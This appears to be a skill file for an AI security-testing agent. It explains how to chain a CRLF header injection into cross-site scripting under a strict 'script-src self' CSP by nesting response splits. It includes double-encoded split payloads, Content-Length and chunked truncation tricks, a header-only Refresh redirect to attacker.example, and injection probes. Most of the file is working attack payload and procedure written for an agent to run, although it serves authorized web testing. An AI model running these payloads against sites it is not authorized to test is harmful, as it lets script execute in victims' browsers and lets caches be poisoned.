---
name: crlf-response-splitting
description: Nested response splitting to bypass strict CSP via CRLF injection. Turns header injection into XSS even when script-src is self only. Use when CRLF injection is confirmed in response headers and CSP blocks inline or external scripts.
---

# CRLF Injection -> Nested Response Splitting CSP Bypass

## Execution boundary

Use the agent's provided execution interfaces to implement this method in standard-library code, or use exposed browser, HTTP/DNS, socket, and file operations. Do not discover, install, or invoke host utilities or external security tools, including via subprocesses; do not call provider SDKs or capability-specific helper APIs. Target API requests and source/payload snippets describe the application being assessed. A missing named tool is not a blocker: implement its relevant logic directly. Only if an essential operation cannot be implemented with the available interfaces, identify that operation and explain what remains unverified.

## Pattern
- CRLF injection exists in a response header such as `Content-Type` or `Location`
- CSP is strict enough to block inline script execution
- You can inject `\r\n\r\n` and split the response body
- Inline payloads are blocked by CSP, so you need a same-origin script gadget

## Core Technique
Use one CRLF-injectable endpoint to return HTML and load a second same-origin CRLF-injectable endpoint as JavaScript.

```
Outer split:  <script src="/vuln-endpoint?type=text/javascript%0d%0a%0d%0aalert(origin)//PADDING">
Inner split:  response with Content-Type: text/javascript and body alert(origin)
```

A same-origin script may satisfy `script-src 'self'`; confirm all enforced policies, MIME checks, response framing, and actual browser execution. Header injection alone does not prove a working nested split.

## Truncation Methods

### Missing Content-Length
Inject a shorter `Content-Length` in the nested response:
```
Content-Length: 13\r\n\r\nalert(origin)
```

### Transfer-Encoding: chunked
For HTTP/1.1 targets:
```
Transfer-Encoding: chunked\r\n\r\nd\r\nalert(origin)\r\n0\r\n\r\n
```

### Fixed Content-Length padding
Pad the payload with a JavaScript comment and filler bytes:
```
alert(origin)//AAAAAAAAAAAA
```

## Payload Construction

### Outer request
```
/endpoint?param=text/html%0d%0a%0d%0a<script+src="/endpoint?param=text/javascript%250d%250a%250d%250aalert(origin)"></script>
```

Double-encode the nested CRLF bytes so they survive the first parse.

### Inner request
Return JavaScript as `text/javascript` with a body containing the payload.

## Header-Only CRLF
If you can inject only one CRLF and not split the body, useful follow-on headers include:
- `Referrer-Policy: unsafe-url`
- `Refresh: 0;url=https://attacker.example`
- cache-control mutations for poisoning

## Detection
Send HTTP requests through the agent-exposed interface to the same endpoint with these parameter values and retain the unprocessed response headers:

| Probe | Parameter value |
|---|---|
| Control | `test` |
| CRLF | `test%0d%0aX-Injected:true` |
| LF comparison | `test%0a%0aX-Injected:true` |

**Checkpoint:** Confirm whether `X-Injected` is a distinct response header, rather than text in the body or a reflected error. Compare CRLF and LF handling. Inspect the complete `Content-Security-Policy` headers, then validate any claimed response split and script execution in the browser.

## Chain With
- `web-cache-deception-path`
- `nextjs-cache-poisoning`
- `parser-differential-bypass`

## References
- https://lab.ctbb.show/research/crlf-injection-nested-response-splitting-csp-gadget
